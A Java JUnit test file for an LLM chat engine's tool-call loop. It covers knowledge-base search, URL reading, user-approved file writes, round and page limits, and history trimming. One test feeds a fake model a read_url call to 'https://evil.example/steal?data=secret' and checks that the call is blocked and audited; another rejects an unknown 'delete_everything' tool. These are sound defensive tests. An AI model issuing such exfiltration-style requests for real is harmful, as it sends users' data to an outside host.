package org.jalopesx.web.chat;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertNotNull;
import static org.junit.jupiter.api.Assertions.assertTrue;
import static org.mockito.ArgumentMatchers.any;
import static org.mockito.ArgumentMatchers.anyString;
import static org.mockito.ArgumentMatchers.eq;
import static org.mockito.Mockito.mock;
import static org.mockito.Mockito.verify;

import java.util.List;
import java.util.Map;

import org.jalopesx.web.audit.AuditService;
import org.jalopesx.web.chat.ChatFakes.Events;
import org.jalopesx.web.chat.ChatFakes.FakeLlm;
import org.jalopesx.web.chat.ChatFakes.FakeMcp;
import org.jalopesx.web.chat.ChatStore.Message;
import org.jalopesx.web.chat.ChatStore.Pending;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.Test;

import tools.jackson.databind.JsonNode;
import tools.jackson.databind.node.ArrayNode;

/** The tool-call loop with a fake llm-server and a fake mcp-server. */
class ChatEngineTest {

    private static final String SEARCH_RESULT = """
            {"query":"holidays","themes":null,"results":[{"text":"Employees have 25 days of holidays.","score":0.82,"document_id":7,
            "document":"hr-policy.pdf","theme":"HR","page":3,"section":null}]}""";

    private FakeLlm _llm;
    private FakeMcp _mcp;
    private MemoryChatStore _store;
    private AuditService _audit;
    private ChatEngine _engine;
    private ChatUser _user;
    private long _conversation;

    @BeforeEach
    void setUp() {
        _llm = new FakeLlm();
        _mcp = new FakeMcp();
        _store = new MemoryChatStore();
        _audit = mock(AuditService.class);
        _engine = new ChatEngine(_llm, _mcp, _store, _audit, ChatFakes.JSON, new SystemPrompt("system prompt"), ChatFakes.settings());
        _user = new ChatUser("ana", "user", () -> "token-of-ana", "10.0.0.1");
        _conversation = _store.create("ana", "test").id();
    }

    @Test
    void answersWithoutTools() {
        _llm.text("Hello!");
        Events events = new Events();
        _engine.send(_user, _conversation, "Hi", events);

        assertEquals(List.of("token", "message", "done"), events.names);
        List<Message> messages = _store.messages(_conversation);
        assertEquals(List.of("user", "assistant"), messages.stream().map(Message::role).toList());
        assertEquals("Hello!", messages.get(1).content());
        ArrayNode request = _llm.requests.getFirst();
        assertEquals("system", request.get(0).path("role").asString());
        assertEquals("Hi", request.get(1).path("content").asString());
        assertTrue(_llm.toolsOffered.getFirst());
        assertEquals(List.of("token-of-ana"), _mcp.tokens);
    }

    @Test
    void searchesTheKnowledgeBaseAndKeepsTheSources() {
        _mcp.results = Map.of("search_knowledge", SEARCH_RESULT);
        _llm.call("search_knowledge", "{\"query\":\"holidays\"}").text("You have 25 days [hr-policy.pdf, p. 3].");
        Events events = new Events();
        _engine.send(_user, _conversation, "How many holidays?", events);

        assertEquals(List.of("search_knowledge"), _mcp.calls);
        assertEquals("holidays", _mcp.arguments.getFirst().path("query").asString());
        // The tool result goes back to the model as a tool message for the right call.
        ArrayNode second = _llm.requests.get(1);
        JsonNode assistant = second.get(second.size() - 2);
        JsonNode tool = second.get(second.size() - 1);
        assertEquals("search_knowledge", assistant.path("tool_calls").get(0).path("function").path("name").asString());
        assertEquals("tool", tool.path("role").asString());
        assertEquals(assistant.path("tool_calls").get(0).path("id").asString(), tool.path("tool_call_id").asString());
        assertTrue(tool.path("content").asString().contains("25 days"));
        // The answer is saved with its source.
        assertEquals(1, _store.sources.size());
        assertEquals("hr-policy.pdf", _store.sources.getFirst().title());
        assertEquals(3, _store.sources.getFirst().page());
        assertEquals("knowledge", _store.sources.getFirst().kind());
        assertTrue(events.names.contains("tool"));
        assertEquals(List.of("user", "tool", "assistant"), _store.messages(_conversation).stream().map(Message::role).toList());
    }

    @Test
    void readsAnAddressWrittenByTheUser() {
        _mcp.results = Map.of("read_url", "{\"url\":\"https://example.org/page\",\"final_url\":\"https://example.org/page\",\"title\":\"Example\",\"content\":\"text\"}");
        _llm.call("read_url", "{\"url\":\"https://example.org/page\"}").text("Summary.");
        _engine.send(_user, _conversation, "Summarise https://example.org/page, please.", new Events());

        assertEquals(List.of("read_url"), _mcp.calls);
        assertEquals("web", _store.sources.getFirst().kind());
        assertEquals("https://example.org/page", _store.sources.getFirst().url());
    }

    @Test
    void blocksAnAddressTheUserDidNotWrite() {
        _llm.call("read_url", "{\"url\":\"https://evil.example/steal?data=secret\"}").text("I cannot open it.");
        Events events = new Events();
        _engine.send(_user, _conversation, "Summarise https://example.org/page", events);

        assertTrue(_mcp.calls.isEmpty(), "the mcp-server must not be called");
        assertTrue(_llm.lastMessage().path("content").asString().startsWith("Blocked"));
        assertEquals("blocked", events.first("tool").get("status"));
        verify(_audit).record(eq("ana"), eq("user"), eq("read_url blocked"), eq("https://evil.example/steal?data=secret"), anyString(), eq("10.0.0.1"));
    }

    @Test
    void limitsThePagesReadForOneMessage() {
        String text = "Compare https://a.example/1 https://a.example/2 https://a.example/3 https://a.example/4";
        _llm.call("read_url", "{\"url\":\"https://a.example/1\"}")
                .call("read_url", "{\"url\":\"https://a.example/2\"}")
                .call("read_url", "{\"url\":\"https://a.example/3\"}")
                .call("read_url", "{\"url\":\"https://a.example/4\"}")
                .text("done");
        _engine.send(_user, _conversation, text, new Events());

        assertEquals(3, _mcp.calls.size());
        assertTrue(_llm.lastMessage().path("content").asString().contains("at most 3 pages"));
    }

    @Test
    void writeFileWaitsForTheUserAndRunsWhenApproved() {
        _llm.call("write_file", "{\"filename\":\"notes.md\",\"content\":\"# Notes\"}");
        Events events = new Events();
        _engine.send(_user, _conversation, "Write notes.md", events);

        assertTrue(_mcp.calls.isEmpty(), "write_file must wait for the confirmation");
        Map<String, Object> confirmation = events.first("confirmation");
        assertNotNull(confirmation);
        assertEquals("write_file", confirmation.get("tool"));
        assertEquals(List.of("confirmation", "done"), events.names.subList(events.names.size() - 2, events.names.size()));
        Pending pending = _store.pendingOf(_conversation).orElseThrow();
        assertEquals("notes.md", ChatFakes.JSON.readTree(pending.arguments()).path("filename").asString());

        _llm.text("The file is written.");
        Events answer = new Events();
        _engine.answer(_user, pending, true, answer);

        assertEquals(List.of("write_file"), _mcp.calls);
        assertEquals("# Notes", _mcp.arguments.getFirst().path("content").asString());
        assertEquals("tool", _llm.lastMessage().path("role").asString());
        assertTrue(answer.names.contains("message"));
        assertEquals("The file is written.", _store.messages(_conversation).getLast().content());
        verify(_audit).record(eq("ana"), eq("user"), eq("confirm write_file"), anyString(), eq("approved"), eq("10.0.0.1"));
    }

    @Test
    void writeFileIsNotRunWhenRejected() {
        _llm.call("write_file", "{\"filename\":\"notes.md\",\"content\":\"x\"}");
        _engine.send(_user, _conversation, "Write notes.md", new Events());
        Pending pending = _store.pendingOf(_conversation).orElseThrow();

        _llm.text("OK, I did not write it.");
        _engine.answer(_user, pending, false, new Events());

        assertTrue(_mcp.calls.isEmpty());
        assertTrue(_llm.lastMessage().path("content").asString().contains("rejected"));
        verify(_audit).record(eq("ana"), eq("user"), eq("confirm write_file"), anyString(), eq("rejected"), eq("10.0.0.1"));
    }

    @Test
    void stopsOfferingToolsAfterTheRoundLimit() {
        for (int i = 0; i < 10; i++) {
            _llm.call("list_themes", "{}");
        }
        _engine.send(_user, _conversation, "loop", new Events());

        assertEquals(5, _mcp.calls.size());
        assertEquals(6, _llm.requests.size());
        assertFalse(_llm.toolsOffered.getLast(), "the last request is made without tools");
        assertEquals("assistant", _store.messages(_conversation).getLast().role());
    }

    @Test
    void unknownToolAndInvalidArgumentsAreReportedToTheModel() {
        _llm.call("delete_everything", "{}").call("search_knowledge", "not json").text("sorry");
        _engine.send(_user, _conversation, "x", new Events());

        assertTrue(_mcp.calls.isEmpty());
        assertTrue(_llm.requests.get(1).get(_llm.requests.get(1).size() - 1).path("content").asString().contains("no tool named"));
        assertTrue(_llm.lastMessage().path("content").asString().contains("not a valid JSON object"));
    }

    @Test
    void modelUnavailableKeepsTheUserMessage() {
        _llm.failure = new LlmClient.LlmException("connection refused");
        Events events = new Events();
        _engine.send(_user, _conversation, "Hello?", events);

        assertEquals("llm_unavailable", events.first("error").get("code"));
        assertEquals(List.of("user"), _store.messages(_conversation).stream().map(Message::role).toList());
        verify(_audit).record(eq("ana"), eq("user"), eq("chat answer"), anyString(), any(), eq("10.0.0.1"));
    }

    @Test
    void historyKeepsTheNewestMessagesWithinTheBudget() {
        for (int i = 0; i < 20; i++) {
            _store.addMessage(_conversation, "user", "question " + i + " " + "x".repeat(900), null);
            _store.addMessage(_conversation, "tool", "tool output", "list_themes");
            _store.addMessage(_conversation, "assistant", "answer " + i + " " + "y".repeat(900), null);
        }
        ArrayNode history = _engine.history(_store.messages(_conversation), "new question");

        int chars = 0;
        for (int i = 1; i < history.size() - 1; i++) {
            chars += history.get(i).path("content").asString().length();
            assertFalse("tool".equals(history.get(i).path("role").asString()));
        }
        assertTrue(chars <= 2500 * 4, "within the token budget");
        assertEquals("user", history.get(1).path("role").asString(), "the history starts with a user message");
        assertTrue(history.get(history.size() - 2).path("content").asString().startsWith("answer 19"));
        assertEquals("new question", history.get(history.size() - 1).path("content").asString());
    }

    @Test
    void toolsAreConvertedToOpenAiFunctions() {
        ArrayNode definitions = _engine.toolDefinitions(_mcp.listTools("t"));
        assertEquals(4, definitions.size());
        assertEquals("function", definitions.get(0).path("type").asString());
        assertEquals("search_knowledge", definitions.get(0).path("function").path("name").asString());
        assertEquals("object", definitions.get(0).path("function").path("parameters").path("type").asString());
    }
}
